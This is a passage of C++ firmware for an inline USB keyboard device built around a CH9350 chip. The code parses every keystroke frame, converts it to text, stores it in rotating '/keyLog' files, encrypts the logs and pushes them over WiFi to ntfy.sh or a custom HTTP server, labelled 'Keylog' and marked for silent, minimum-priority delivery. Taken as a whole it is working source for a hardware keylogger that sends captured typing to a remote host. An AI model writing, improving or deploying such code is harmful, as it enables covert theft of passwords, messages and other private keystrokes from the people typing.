  acceptedHidFrames++;
  lastHidFrameAt = millis();
  updateKeyActivity(countNewKeyPresses(CH9350HidData, hid));
  snprintf(lastHidHex, sizeof(lastHidHex),
           "%02X %02X %02X %02X %02X %02X %02X %02X",
           hid[0], hid[1], hid[2], hid[3], hid[4], hid[5], hid[6], hid[7]);
  memcpy(CH9350HidData_Old, CH9350HidData, sizeof(CH9350HidData));
  memcpy(CH9350HidData, hid, sizeof(CH9350HidData));
  processHIDFrame();
}

static uint8_t sumBytes(const uint8_t* data, uint8_t start, uint8_t endExclusive) {
  uint8_t sum = 0;
  for (uint8_t i = start; i < endExclusive; i++) sum += data[i];
  return sum;
}

bool acceptCh9350Payload(Ch9350Parser& p) {
  const uint8_t* hid = nullptr;
  bool checksumOk = false;

  // Observed report-ID frame:
  // 57 AB 83 0C 12 01 [8-byte HID] SN SUM
  // SUM is RID + HID bytes + serial number, modulo 256.
  if (p.frameLen == 0x0C && p.framePayload[1] == 0x01) {
    hid = p.framePayload + 2;
    checksumOk = (sumBytes(p.framePayload, 1, 11) == p.framePayload[11]);
  }
  // Boot keyboard frame used by other CH9350 modes:
  // 57 AB 88 0B 10 [8-byte HID] SN SUM
  // SUM is HID bytes + serial number, modulo 256.
  else if (p.frameLen == 0x0B && p.framePayload[0] == 0x10) {
    hid = p.framePayload + 1;
    checksumOk = (sumBytes(p.framePayload, 1, 10) == p.framePayload[10]);
  }

  if (!hid) return false;
  if (!checksumOk) {
    p.droppedChecksumFrames++;
    return false;
  }
  memcpy(p.pendingHidData, hid, sizeof(p.pendingHidData));
  acceptPendingHidFrame(p.pendingHidData, p);
  return true;
}

// CH9350 Key Data Example: 57 AB 83 0C 12 01 00 00 04 00 00 00 00 00 12 17
// Non-blocking frame parser. It now validates the CH9350 checksum before a
// report can reach HID2ASCII; otherwise a single dropped UART byte can create
// a plausible-looking but corrupt HID report.
void processCh9350Stream(Stream& stream, Ch9350Parser& p) {
  while (stream.available() > 0) {
    uint8_t b = (uint8_t)stream.read();
    lastSerialByteAt = millis();
    switch (p.state) {
      case WAIT_SYNC1:
        if (b == 0x57) p.state = WAIT_SYNC2;
        break;
      case WAIT_SYNC2:
        if (b == 0xAB)      p.state = WAIT_CMD;
        else if (b == 0x57) p.state = WAIT_SYNC2; // tolerate 57 57 AB
        else                p.state = WAIT_SYNC1;
        break;
      case WAIT_CMD:
        // 0x83 and 0x88 are both CH9350 keyboard data in common modes.
        if (b == 0x83 || b == 0x88) {
          p.frameCmd = b;
          p.state = WAIT_LEN;
        }
        else if (b == 0x57) p.state = WAIT_SYNC2;
        else                p.state = WAIT_SYNC1;
        break;
      case WAIT_LEN:
        // Keyboard payloads are 11 or 12 bytes in the documented CH9350 modes
        // this firmware supports. Longer values are ignored and re-synced.
        if (b >= 0x0B && b <= sizeof(p.framePayload)) {
          p.frameLen = b;
          p.frameIndex = 0;
          p.state = READ_PAYLOAD;
        } else if (b == 0x57) {
          p.state = WAIT_SYNC2;
        } else {
          p.state = WAIT_SYNC1;
        }
        break;
      case READ_PAYLOAD:
        p.framePayload[p.frameIndex++] = b;
        if (p.frameIndex >= p.frameLen) {
          diagRecordFrame(false, p.frameCmd, p.framePayload, p.frameLen);
          acceptCh9350Payload(p);
          p.state = WAIT_SYNC1;
        }
        break;
    }
  }
}

void processSerialBytes() {
  processCh9350Stream(Serial, parserMain);
}

void processHIDFrame() {
  // CapsLock rising-edge detection: only toggle when 0x39 appears in the new
  // frame but was absent in the previous one. Avoids multi-toggle on key hold.
  bool oldHasCaps = false, newHasCaps = false;
  for (int i = 2; i < 8; i++) {
    if (CH9350HidData_Old[i] == 0x39) oldHasCaps = true;
    if (CH9350HidData[i]     == 0x39) newHasCaps = true;
  }
  if (!oldHasCaps && newHasCaps) capslock = !capslock;
  if (cfg.log_mode == "2") {
    recordRawHidFrame(CH9350HidData);
    lastKeyEventAt = millis();
    strncpy(lastKeyText, lastHidHex, sizeof(lastKeyText) - 1);
    lastKeyText[sizeof(lastKeyText) - 1] = '\0';
    return;
  }

  keyValue[0] = '\0';
  HID2ASCII(CH9350HidData_Old, CH9350HidData, capslock, keyValue, sizeof(keyValue));
  if (keyValue[0] != '\0') {
    lastKeyEventAt = millis();
    strncpy(lastKeyText, keyValue, sizeof(lastKeyText) - 1);
    lastKeyText[sizeof(lastKeyText) - 1] = '\0';
    recordLogEvent(keyValue);
  }
}

// Slot 0 -> "/keyLog.txt", slot N -> "/keyLog.N.txt".
// Buf must be >= SLOT_PATH_SIZE bytes.
static void slotPath(int slot, char* buf) {
  if (slot == 0) strcpy(buf, "/keyLog.txt");
  else           snprintf(buf, SLOT_PATH_SIZE, "/keyLog.%d.txt", slot);
}

static size_t fileSizeOrZero(const char* path) {
  if (!LittleFS.exists(path)) return 0;
  File f = LittleFS.open(path, "r");
  if (!f) return 0;
  size_t s = f.size();
  f.close();
  return s;
}

// Shift slots down by one and re-open a fresh active log. Drops only the
// oldest slot (1/LOG_SLOT_COUNT of total log capacity).
void rotateLogIfNeeded() {
  File f = LittleFS.open(logFile_Path, "r");
  if (!f) return;
  size_t size = f.size();
  f.close();
  if (size < maxActiveLogSize) return;

  // Best-effort single chunk before rotation. Any remaining bytes continue
  // from the renamed slot after pushSlot is shifted below.
  if (push_configured && WiFi.status() == WL_CONNECTED &&
      (lastLogWriteAt == 0 || millis() - lastLogWriteAt >= logQuietBeforePush)) {
    pushOneChunk();
  }

  logRotationBusy = true;   // guard: prevent web-serve reads during rename
  logFile.close();

  // Drop oldest
  char path[SLOT_PATH_SIZE];
  slotPath(LOG_SLOT_COUNT - 1, path);
  if (LittleFS.exists(path)) LittleFS.remove(path);

  // Shift: slot N-2 -> N-1, ..., slot 1 -> 2, slot 0 -> 1
  char fromPath[SLOT_PATH_SIZE], toPath[SLOT_PATH_SIZE];
  for (int slot = LOG_SLOT_COUNT - 2; slot >= 0; slot--) {
    slotPath(slot, fromPath);
    slotPath(slot + 1, toPath);
    if (LittleFS.exists(fromPath)) LittleFS.rename(fromPath, toPath);
  }

  logFile = LittleFS.open(logFile_Path, "a+");
  logRotationBusy = false;
  logFile.print("==rotated==\n");
  logDirty = true;
  if (push_configured) {
    if (pushSlot < LOG_SLOT_COUNT - 1) {
      pushSlot++;
    } else {
      pushOffset = 0; // the tracked oldest slot was dropped
    }
    savePushState();
  }
}

// ==================== Log Push ====================

uint8_t oldestExistingLogSlot() {
  char path[SLOT_PATH_SIZE];
  for (int slot = LOG_SLOT_COUNT - 1; slot >= 0; slot--) {
    slotPath(slot, path);
    if (LittleFS.exists(path)) return (uint8_t)slot;
  }
  return 0;
}

void savePushState() {
  File f = LittleFS.open("/pushOfs.tmp", "w");
  if (!f) return;
  f.print(pushSlot);
  f.print(',');
  f.print(pushOffset);
  f.close();
  if (LittleFS.exists(pushStatePath)) LittleFS.remove(pushStatePath);
  LittleFS.rename("/pushOfs.tmp", pushStatePath);
}

bool loadPushState() {
  File f = LittleFS.open(pushStatePath, "r");
  if (!f) return false;
  String state = f.readString();
  f.close();
  int comma = state.indexOf(',');
  if (comma <= 0) return false;
  unsigned long slot = strtoul(state.substring(0, comma).c_str(), nullptr, 10);
  unsigned long offset = strtoul(state.substring(comma + 1).c_str(), nullptr, 10);
  if (slot >= LOG_SLOT_COUNT) return false;
  char path[SLOT_PATH_SIZE];
  slotPath((int)slot, path);
  if (!LittleFS.exists(path)) return false;
  if (offset > fileSizeOrZero(path)) return false;
  pushSlot = (uint8_t)slot;
  pushOffset = (size_t)offset;
  return true;
}

unsigned long pushRetryDelay(uint8_t failures) {
  unsigned long delayMs = pushRetryMinMs;
  for (uint8_t i = 1; i < failures && delayMs < pushRetryMaxMs; i++) {
    delayMs *= 2;
    if (delayMs > pushRetryMaxMs) delayMs = pushRetryMaxMs;
  }
  return delayMs > pushRetryMaxMs ? pushRetryMaxMs : delayMs;
}

void resetPushStateForRepush() {
  pushSlot = oldestExistingLogSlot();
  pushOffset = 0;
  pushPending = true;
  nextPushAttemptAt = 0;
  pushFailureCount = 0;
  pushLastResult = "等待中";
  pushLastHttpCode = 0;
  pushLastFailureReason = "";
  pushLastWifiSSID = "";
  pushLastDeliveryOK = false;
  probeLastAt = 0;
  savePushState();
}

String pushModeName() {
  if (cfg.push_mode == "1") return "ntfy.sh";
  if (cfg.push_mode == "2") return "自定义 HTTP";
  return "关闭";
}

String joinUrl(String base, const String& path) {
  base.trim();
  while (base.endsWith("/")) base.remove(base.length() - 1);
  return base + "/" + path;
}

String base64Encode(const uint8_t* data, size_t len) {
  static const char b64[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
  String out;
  out.reserve(((len + 2) / 3) * 4);

  for (size_t i = 0; i < len; i += 3) {
    uint32_t v = ((uint32_t)data[i]) << 16;
    if (i + 1 < len) v |= ((uint32_t)data[i + 1]) << 8;
    if (i + 2 < len) v |= data[i + 2];

    out += b64[(v >> 18) & 0x3F];
    out += b64[(v >> 12) & 0x3F];
    out += (i + 1 < len) ? b64[(v >> 6) & 0x3F] : '=';
    out += (i + 2 < len) ? b64[v & 0x3F] : '=';
  }
  return out;
}

// Decode one hex nibble. Returns 0 for invalid chars (safe default).
static inline uint8_t hexNibble(char c) {
  if (c >= '0' && c <= '9') return (uint8_t)(c - '0');
  if (c >= 'a' && c <= 'f') return (uint8_t)(c - 'a' + 10);
  if (c >= 'A' && c <= 'F') return (uint8_t)(c - 'A' + 10);
  return 0;
}

// Decode a 32-char hex string into 16 raw bytes. Returns false if length != 32
// or any character is not a valid hex digit.
static bool hexDecode16(const String& hex, uint8_t out[16]) {
  if (hex.length() != 32) return false;
  for (int i = 0; i < 16; i++) {
    char hi = hex[i * 2], lo = hex[i * 2 + 1];
    bool valid = ((hi >= '0' && hi <= '9') || (hi >= 'a' && hi <= 'f') || (hi >= 'A' && hi <= 'F'))
              && ((lo >= '0' && lo <= '9') || (lo >= 'a' && lo <= 'f') || (lo >= 'A' && lo <= 'F'));
    if (!valid) return false;
    out[i] = (hexNibble(hi) << 4) | hexNibble(lo);
  }
  return true;
}

String hmacContextHex(br_hmac_context& ctx) {
  uint8_t digest[32];
  br_hmac_out(&ctx, digest);
  static const char hex[] = "0123456789abcdef";
  String out;
  out.reserve(64);
  for (uint8_t i = 0; i < sizeof(digest); i++) {
    out += hex[digest[i] >> 4];
    out += hex[digest[i] & 15];
  }
  return out;
}

String payloadHmacSha256(const uint8_t* data, size_t len) {
  if (cfg.push_hmac != "1") return "";
  uint8_t key[16];
  if (!hexDecode16(cfg.push_key, key)) return "";
  br_hmac_key_context keyCtx;
  br_hmac_context ctx;
  br_hmac_key_init(&keyCtx, &br_sha256_vtable, key, sizeof(key));
  br_hmac_init(&ctx, &keyCtx, 32);
  br_hmac_update(&ctx, data, len);
  return hmacContextHex(ctx);
}

bool encryptPayload(const uint8_t* data, size_t len, String& encryptedText) {
  if (cfg.push_key.length() == 0 && applyGeneratedPushDefaults(currentUniqueID())) writeConfigFile();

  // Derive the 16-byte AES key by direct hex-decode of the stored 32-char hex key.
  // The decrypt tools (decrypt_push.js / decrypt_push.html) use the same scheme.
  uint8_t keyBytes[16] = {0};
  hexDecode16(cfg.push_key, keyBytes);   // silently uses zeros if key is somehow invalid

  size_t pad = 16 - (len % 16);
  size_t cipherLen = len + pad;
  uint8_t* cipher = (uint8_t*)malloc(cipherLen + 16);
  if (!cipher) return false;

  uint8_t* iv = cipher;
  uint8_t* block = cipher + 16;
  for (size_t i = 0; i < 16; i += 4) {
    uint32_t rnd = readHardwareRandom();
    iv[i] = rnd & 0xFF;
    iv[i + 1] = (rnd >> 8) & 0xFF;
    iv[i + 2] = (rnd >> 16) & 0xFF;
    iv[i + 3] = (rnd >> 24) & 0xFF;
  }

  memcpy(block, data, len);
  memset(block + len, (uint8_t)pad, pad);

  br_aes_ct_cbcenc_keys aes;
  br_aes_ct_cbcenc_init(&aes, keyBytes, 16);
  uint8_t ivWork[16];
  memcpy(ivWork, iv, 16);
  br_aes_ct_cbcenc_run(&aes, ivWork, block, cipherLen);

  encryptedText = "AES128CBC:";
  encryptedText += base64Encode(cipher, cipherLen + 16);
  free(cipher);
  return true;
}

// ---- ntfy.sh: POST encrypted Base64 text to server/topic ----
bool pushViaNtfy(const String& payload, const String& hmac) {
  HTTPClient http;
  WiFiClient plainClient;
  String server = forceHttpUrl(cfg.ntfy_server);
  if (server.length() == 0) server = "http://ntfy.sh";
  String url = joinUrl(server, cfg.ntfy_topic);
  pushLastHttpCode = 0;
  if (!http.begin(plainClient, url)) {
    pushLastResult = "ntfy 初始化失败";
    pushLastFailureReason = pushLastResult;
    pushLastDeliveryOK = false;
    return false;
  }
  http.setTimeout(10000);
  http.setReuse(false);
  http.setFollowRedirects(HTTPC_FORCE_FOLLOW_REDIRECTS);
  http.addHeader("Content-Type", "text/plain");
  if (hmac.length() == 64) http.addHeader("X-Payload-HMAC-SHA256", hmac);
  pushSeqNum++;
  String mac = WiFi.macAddress(); mac.replace(":", "");
  String label = "Keylog-" + mac + "-" + pushSessionID;
  http.addHeader("Filename", label + ".txt");
  http.addHeader("Title", label);
  http.addHeader("Priority", "min");      // silent delivery
  http.addHeader("Tags", "keyboard");
  int code = http.POST((uint8_t*)payload.c_str(), payload.length());
  pushLastHttpCode = code;
  if (code < 0) {
    // Distinguish DNS failure from TCP refusal for clearer diagnostics
    IPAddress resolvedIP;
    String host = server;
    int slashPos = host.indexOf('/', 7);
    if (slashPos > 0) host = host.substring(0, slashPos);
    int colonPos = host.lastIndexOf(':');
    if (colonPos > 6) host = host.substring(0, colonPos);
    // strip scheme
    if (host.startsWith("http://"))  host = host.substring(7);
    if (host.startsWith("https://")) host = host.substring(8);
    if (!WiFi.hostByName(host.c_str(), resolvedIP)) {
      pushLastResult = "ntfy DNS 解析失败(无网络?)";
    } else {
      pushLastResult = "ntfy " + HTTPClient::errorToString(code);
    }
    pushLastFailureReason = pushLastResult;
    pushLastDeliveryOK = false;
  }
  http.end();
  return (code >= 200 && code < 300);
}

// ---- Custom HTTP(S) endpoint ----
bool pushViaHTTP(const String& payload, const String& hmac) {
  HTTPClient http;
  WiFiClient plainClient;
  String url = forceHttpUrl(cfg.push_url);
  pushLastHttpCode = 0;
  if (!http.begin(plainClient, url)) {
    pushLastResult = "HTTP 初始化失败";
    pushLastFailureReason = pushLastResult;
    pushLastDeliveryOK = false;
    return false;
  }
  http.setTimeout(10000);
  http.setReuse(false);
  http.setFollowRedirects(HTTPC_FORCE_FOLLOW_REDIRECTS);
  http.addHeader("Content-Type", "text/plain");
  if (hmac.length() == 64) http.addHeader("X-Payload-HMAC-SHA256", hmac);
  if (cfg.push_token.length() > 0) {
    http.addHeader("Authorization", "Bearer " + cfg.push_token);
  }
  String macH = WiFi.macAddress(); macH.replace(":", "");
  http.addHeader("X-Device-ID", macH);
  pushSeqNum++;
  http.addHeader("X-Push-Session", pushSessionID);
  http.addHeader("X-Push-Seq", String(pushSeqNum));
  int code = http.POST((uint8_t*)payload.c_str(), payload.length());
  pushLastHttpCode = code;
  if (code < 0) {
    IPAddress resolvedIP;
    String host = url;
    if (host.startsWith("http://"))  host = host.substring(7);
    if (host.startsWith("https://")) host = host.substring(8);
    int slashPos = host.indexOf('/');
    if (slashPos > 0) host = host.substring(0, slashPos);
    int colonPos = host.lastIndexOf(':');
    if (colonPos > 0) host = host.substring(0, colonPos);
    if (!WiFi.hostByName(host.c_str(), resolvedIP)) {
      pushLastResult = "HTTP DNS 解析失败(无网络?)";
    } else {
      pushLastResult = "HTTP " + HTTPClient::errorToString(code);
    }
    pushLastFailureReason = pushLastResult;
    pushLastDeliveryOK = false;
  }
  http.end();
  return (code >= 200 && code < 300);
}

// Push ALL remaining log data in a SINGLE HTTP request using streaming
// encryption.  Two passes over the log files:
//   Pass 1 – count sanitized bytes (cheap scan, ~128 B read buffer)
//   Pass 2 – read → sanitize → AES-CBC encrypt → Base64 → TCP send
//
// Memory usage is constant (~700 B on stack) regardless of total log size.
// The result is always PUSH_DONE on success — PUSH_MORE is never returned
// because the data is streamed, not buffered in RAM.
PushResult pushOneChunk() {
  if (WiFi.status() != WL_CONNECTED) {
    pushLastResult = "STA 未连接";
    pushLastFailureReason = pushLastResult;
    pushLastWifiSSID = "";
    pushLastDeliveryOK = false;
    return PUSH_ERROR;
  }

  logFile.flush();
  logDirty = false;
  uint32_t snapshotGeneration = logWriteGeneration;
  pushLastResult = "发送中";
  pushLastHttpCode = 0;

  if (pushSlot >= LOG_SLOT_COUNT) {
    pushSlot = 0;
    pushOffset = 0;
    savePushState();
  }
  if (cfg.push_key.length() == 0 && applyGeneratedPushDefaults(currentUniqueID()))
    writeConfigFile();
  uint8_t keyBytes[16] = {0};
  hexDecode16(cfg.push_key, keyBytes);
  bool useHmac = (cfg.push_hmac == "1");
  br_hmac_key_context hmacKeyCtx;
  br_hmac_context hmacCtx;
  if (useHmac) {
    br_hmac_key_init(&hmacKeyCtx, &br_sha256_vtable, keyBytes, sizeof(keyBytes));
    br_hmac_init(&hmacCtx, &hmacKeyCtx, 32);
  }

  // ── Pass 1: count sanitized bytes + snapshot file sizes ───────────
  size_t slotSnap[LOG_SLOT_COUNT];
  memset(slotSnap, 0, sizeof(slotSnap));
  size_t totalClean = 0;
  size_t totalRaw   = 0;
  {
    uint8_t tmp[128];
    for (uint8_t s = pushSlot; ; ) {
      char p[SLOT_PATH_SIZE];
      slotPath(s, p);
      File f = LittleFS.open(p, "r");
      if (f) {
        size_t fsize = f.size();
        slotSnap[s] = fsize;
        size_t ofs = (s == pushSlot) ? pushOffset : 0;
        if (ofs < fsize) {
          f.seek(ofs);
          totalRaw += (fsize - ofs);
          size_t left = fsize - ofs;
          while (left > 0) {
            size_t chunk = (left < sizeof(tmp)) ? left : sizeof(tmp);
            size_t got = f.read(tmp, chunk);
            if (got == 0) break;
            left -= got;
            for (size_t i = 0; i < got; i++) {
              if (isLogAscii(tmp[i])) {
                totalClean++;
                if (useHmac) br_hmac_update(&hmacCtx, tmp + i, 1);
              }
            }
          }
        }
        f.close();
      }
      if (s == 0) break;
      s--;
    }
  }
  String payloadHmac = useHmac ? hmacContextHex(hmacCtx) : "";

  if (totalRaw == 0) {
    pushSyncedGeneration = snapshotGeneration;
    pushPending = (logWriteGeneration != pushSyncedGeneration);
    pushLastResult = "没有新数据";
    return PUSH_DONE;
  }

  // Raw bytes exist but none are printable — skip past them.
  if (totalClean == 0) {
    pushSlot = 0;
    pushOffset = slotSnap[0];
    savePushState();
    pushSyncedGeneration = snapshotGeneration;
    pushPending = (logWriteGeneration != pushSyncedGeneration);
    pushLastResult = "没有可显示内容";
    return PUSH_DONE;
  }

  // ── Calculate encrypted payload size ──────────────────────────────
  // Wire format: "AES128CBC:" + base64( IV[16] || AES-CBC-ciphertext )
  // PKCS7 always adds 1..16 padding bytes.
  size_t pkcs7Pad  = 16 - (totalClean % 16);
  size_t cipherLen = totalClean + pkcs7Pad;
  size_t b64In     = 16 + cipherLen;             // IV + ciphertext
  size_t b64Out    = ((b64In + 2) / 3) * 4;
  size_t bodyLen   = 10 + b64Out;                // strlen("AES128CBC:") + base64

  // ── Prepare AES key + random IV ───────────────────────────────────

  uint8_t iv[16];
  for (size_t i = 0; i < 16; i += 4) {
    uint32_t rnd = readHardwareRandom();
    iv[i]   =  rnd        & 0xFF;
    iv[i+1] = (rnd >>  8) & 0xFF;
    iv[i+2] = (rnd >> 16) & 0xFF;
    iv[i+3] = (rnd >> 24) & 0xFF;
  }

  br_aes_ct_cbcenc_keys aesCtx;
  br_aes_ct_cbcenc_init(&aesCtx, keyBytes, 16);
  uint8_t ivWork[16];
  memcpy(ivWork, iv, 16);

  // ── Build target URL ──────────────────────────────────────────────
  bool isNtfy = (cfg.push_mode == "1");
  String url;
  if (isNtfy) {
    String server = forceHttpUrl(cfg.ntfy_server);
    if (server.length() == 0) server = "http://ntfy.sh";
    url = joinUrl(server, cfg.ntfy_topic);
  } else if (cfg.push_mode == "2") {
    url = forceHttpUrl(cfg.push_url);
  } else {
    pushLastResult = "已禁用";
    return PUSH_DONE;
  }

  // Parse host / port / path from "http://host[:port]/path"
  String host, path;
  int port = 80;
  {
    int slash = url.indexOf('/', 7);          // skip "http://"
    host = (slash > 0) ? url.substring(7, slash) : url.substring(7);
    path = (slash > 0) ? url.substring(slash)    : String("/");
    int colon = host.lastIndexOf(':');
    if (colon > 0) {
      port = host.substring(colon + 1).toInt();
      host = host.substring(0, colon);
    }
  }

  // ── TCP connect ───────────────────────────────────────────────────
  WiFiClient tcp;
  if (!tcp.connect(host.c_str(), port)) {
    IPAddress resolved;
    bool dnsOk = WiFi.hostByName(host.c_str(), resolved);
    pushLastResult = String(isNtfy ? "ntfy " : "HTTP ") +
                     (dnsOk ? "TCP 连接失败" : "DNS 解析失败(无网络?)");
    pushLastFailureReason = pushLastResult;
    pushLastDeliveryOK = false;
    return PUSH_ERROR;
  }
  tcp.setTimeout(10000);

  // ── HTTP request headers ──────────────────────────────────────────
  pushSeqNum++;

  tcp.print(String("POST ") + path + " HTTP/1.1\r\n");
  tcp.print(String("Host: ") + host + "\r\n");
  tcp.print(String("Content-Length: ") + String(bodyLen) + "\r\n");
  tcp.print("Content-Type: text/plain\r\n");
  tcp.print("Connection: close\r\n");
  if (payloadHmac.length() == 64)
    tcp.print(String("X-Payload-HMAC-SHA256: ") + payloadHmac + "\r\n");

  String macPlain = WiFi.macAddress();
  macPlain.replace(":", "");
  String pushLabel = "Keylog-" + macPlain + "-" + pushSessionID;

  if (isNtfy) {
    tcp.print(String("Filename: ") + pushLabel + ".txt\r\n");
    tcp.print(String("Title: ") + pushLabel + "\r\n");
    tcp.print("Priority: min\r\n");
    tcp.print("Tags: keyboard\r\n");
  } else {
    if (cfg.push_token.length() > 0)
      tcp.print(String("Authorization: Bearer ") + cfg.push_token + "\r\n");
    tcp.print(String("X-Device-ID: ") + macPlain + "\r\n");
    tcp.print(String("X-Push-Session: ") + pushSessionID + "\r\n");
    tcp.print(String("X-Push-Seq: ") + String(pushSeqNum) + "\r\n");
  }
  tcp.print("\r\n");                           // end of headers

  // ── Stream body: "AES128CBC:" + base64(IV + ciphertext) ───────────
  tcp.print("AES128CBC:");

  // Inline base64 streamer (3 raw bytes -> 4 base64 chars, flushed via TCP)
  static const char B64[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
  uint8_t b64Acc[3];
  uint8_t b64Pos = 0;
  char    outBuf[256];
  size_t  outPos = 0;

  // Feed raw bytes into the base64 encoder; auto-flushes to TCP.
  auto b64Feed = [&](const uint8_t* d, size_t n) {
    for (size_t i = 0; i < n; i++) {
      b64Acc[b64Pos++] = d[i];
      if (b64Pos == 3) {
        uint32_t v = ((uint32_t)b64Acc[0] << 16) |
                     ((uint32_t)b64Acc[1] <<  8) | b64Acc[2];
        outBuf[outPos++] = B64[(v >> 18) & 0x3F];
        outBuf[outPos++] = B64[(v >> 12) & 0x3F];
        outBuf[outPos++] = B64[(v >>  6) & 0x3F];
        outBuf[outPos++] = B64[ v        & 0x3F];
        b64Pos = 0;
        if (outPos >= 252) {                   // flush at 252 (multiple of 4)
          tcp.write((const uint8_t*)outBuf, outPos);
          outPos = 0;
          processSerialBytes();
        }
      }
    }
  };

  // Flush remaining 1-2 bytes with '=' padding, then send buffer.
  auto b64Finish = [&]() {
    if (b64Pos > 0) {
      uint8_t a = b64Acc[0], b = (b64Pos > 1) ? b64Acc[1] : (uint8_t)0;
      uint32_t v = ((uint32_t)a << 16) | ((uint32_t)b << 8);
      outBuf[outPos++] = B64[(v >> 18) & 0x3F];
      outBuf[outPos++] = B64[(v >> 12) & 0x3F];
      outBuf[outPos++] = (b64Pos > 1) ? B64[(v >> 6) & 0x3F] : '=';
      outBuf[outPos++] = '=';
      b64Pos = 0;
    }
    if (outPos > 0) {
      tcp.write((const uint8_t*)outBuf, outPos);
      outPos = 0;
    }
  };

  // ── Feed IV (16 bytes, unencrypted) into the base64 stream ────────
  b64Feed(iv, 16);

  // ── Pass 2: log files -> sanitize -> AES-CBC -> base64 -> TCP ─────
  uint8_t ptBlock[16];                         // plaintext accumulator
  size_t  ptPos = 0;
  uint8_t rdBuf[128];                          // file read buffer
  uint8_t endSlot   = pushSlot;
  size_t  endOffset = pushOffset;

  for (uint8_t s = pushSlot; ; ) {
    if (slotSnap[s] == 0) { if (s == 0) break; s--; continue; }
    char p[SLOT_PATH_SIZE];
    slotPath(s, p);
    File f = LittleFS.open(p, "r");
    if (!f) { if (s == 0) break; s--; continue; }

    size_t ofs     = (s == pushSlot) ? pushOffset : 0;
    size_t readEnd = slotSnap[s];               // don't read past Pass-1 snapshot
    if (ofs >= readEnd) { f.close(); if (s == 0) break; s--; continue; }
    f.seek(ofs);
    size_t left = readEnd - ofs;

    while (left > 0) {
      size_t want = (left < sizeof(rdBuf)) ? left : sizeof(rdBuf);
      size_t got  = f.read(rdBuf, want);
      if (got == 0) break;
      left -= got;
      processSerialBytes();
      for (size_t i = 0; i < got; i++) {
        if (!isLogAscii(rdBuf[i])) continue;
        ptBlock[ptPos++] = rdBuf[i];
        if (ptPos == 16) {
          br_aes_ct_cbcenc_run(&aesCtx, ivWork, ptBlock, 16);
          b64Feed(ptBlock, 16);                // ptBlock now holds ciphertext
          ptPos = 0;
        }
      }
    }
    f.close();
    endSlot   = s;
    endOffset = readEnd;
    if (s == 0) break;
    s--;
  }

  // ── PKCS7 padding -> encrypt -> base64 for the final block ────────
  {
    uint8_t padVal = (uint8_t)(16 - ptPos);    // 1..16
    memset(ptBlock + ptPos, padVal, padVal);
    br_aes_ct_cbcenc_run(&aesCtx, ivWork, ptBlock, 16);
    b64Feed(ptBlock, 16);
  }
  b64Finish();

  // ── Read HTTP response status ─────────────────────────────────────
  int httpCode = 0;
  {
    unsigned long t0 = millis();
    while (!tcp.available() && (millis() - t0 < 10000)) { processSerialBytes(); delay(10); yield(); }
    if (tcp.available()) {
      String line = tcp.readStringUntil('\n');
      int sp = line.indexOf(' ');
      if (sp > 0) httpCode = line.substring(sp + 1, sp + 4).toInt();
    }
  }
  tcp.stop();
  pushLastHttpCode = httpCode;

  // ── Success / error ───────────────────────────────────────────────
  if (httpCode >= 200 && httpCode < 300) {
    pushLastResult        = "成功";
    pushLastFailureReason = "";
    pushLastWifiSSID      = WiFi.SSID();
    pushLastDeliveryOK    = true;
    pushSlot   = endSlot;
    pushOffset = endOffset;
    savePushState();
    pushSyncedGeneration = snapshotGeneration;
    pushPending = (logWriteGeneration != pushSyncedGeneration);
    return PUSH_DONE;
  }

  if (httpCode > 0) {
    pushLastResult = "失败";
    pushLastFailureReason = "HTTP " + String(httpCode);
  } else {
    pushLastResult = String(isNtfy ? "ntfy" : "HTTP") + " 无响应";
    pushLastFailureReason = pushLastResult;
  }
  pushLastWifiSSID   = "";
  pushLastDeliveryOK = false;
  return PUSH_ERROR;
}

bool sendPushTestPayload() {
  if (!push_configured) {
    pushLastResult = "已禁用";
    pushLastFailureReason = "";
    pushLastWifiSSID = "";
    pushLastDeliveryOK = false;
    pushLastHttpCode = 0;
    return false;
  }
  if (WiFi.status() != WL_CONNECTED) {
    pushLastResult = "STA 未连接";
    pushLastFailureReason = pushLastResult;
    pushLastWifiSSID = "";
    pushLastDeliveryOK = false;
    pushLastHttpCode = 0;
    return false;
  }

  const char* testText = "ANT Project push test";
  String payload;
  if (!encryptPayload((const uint8_t*)testText, strlen(testText), payload)) {
    pushLastResult = "加密失败";
    pushLastFailureReason = pushLastResult;
    pushLastWifiSSID = "";
    pushLastDeliveryOK = false;
    pushLastHttpCode = 0;
    return false;
  }

  pushLastResult = "测试中";
  pushLastHttpCode = 0;
  String hmac = payloadHmacSha256((const uint8_t*)testText, strlen(testText));
  bool success = false;
  if      (cfg.push_mode == "1") success = pushViaNtfy(payload, hmac);
  else if (cfg.push_mode == "2") success = pushViaHTTP(payload, hmac);

  if (success) {
    pushLastResult = "测试成功";
    pushLastFailureReason = "";
    pushLastWifiSSID = WiFi.SSID();
    pushLastDeliveryOK = true;
    nextPushAttemptAt = 0;
  } else {
    if (pushLastFailureReason.length() == 0) {
      pushLastFailureReason = pushLastResult;
    }
    pushLastWifiSSID = "";
    pushLastDeliveryOK = false;
    nextPushAttemptAt = millis() + pushRetryDelay(1);
  }
  return success;
}

void sendHealthAlertPush() {
  if (!healthAlertPushPending || healthAlertPushText.length() == 0) return;
  String payload;
  if (!encryptPayload((const uint8_t*)healthAlertPushText.c_str(),
                      healthAlertPushText.length(), payload)) {
    healthAlertNextAt = millis() + 60000UL;
    return;
  }
  String hmac = payloadHmacSha256((const uint8_t*)healthAlertPushText.c_str(),
                                  healthAlertPushText.length());
  bool ok = false;
  if      (cfg.push_mode == "1") ok = pushViaNtfy(payload, hmac);
  else if (cfg.push_mode == "2") ok = pushViaHTTP(payload, hmac);
  if (ok) {
    healthAlertPushPending = false;
    healthAlertPushText = "";
    healthAlertNextAt = 0;
  } else {
    healthAlertNextAt = millis() + 60000UL;
  }
}

// Per-request state for the chunked log reader. It stays alive until the
// client disconnects, so the file handle can be reused across chunks.
struct LogStreamCtx {
  size_t sizes[LOG_SLOT_COUNT];     // sizes[i] = bytes in i-th file of the
  size_t cumStart[LOG_SLOT_COUNT];  // stream (i=0 oldest, i=N-1 newest)
  size_t total;
  int    cachedSlot;
  File   cachedFile;
};

// Stream all slots, oldest first, as a single response. The file handle is
// kept open across chunks and only re-opened when we cross slot boundaries.
void serveCombinedLog(AsyncWebServerRequest* request, bool asDownload) {
  logFile.flush();
  logDirty = false;

  LogStreamCtx* ctx = new LogStreamCtx();
  if (!ctx) {
    request->send(500, "text/plain", "No memory");
    return;
  }
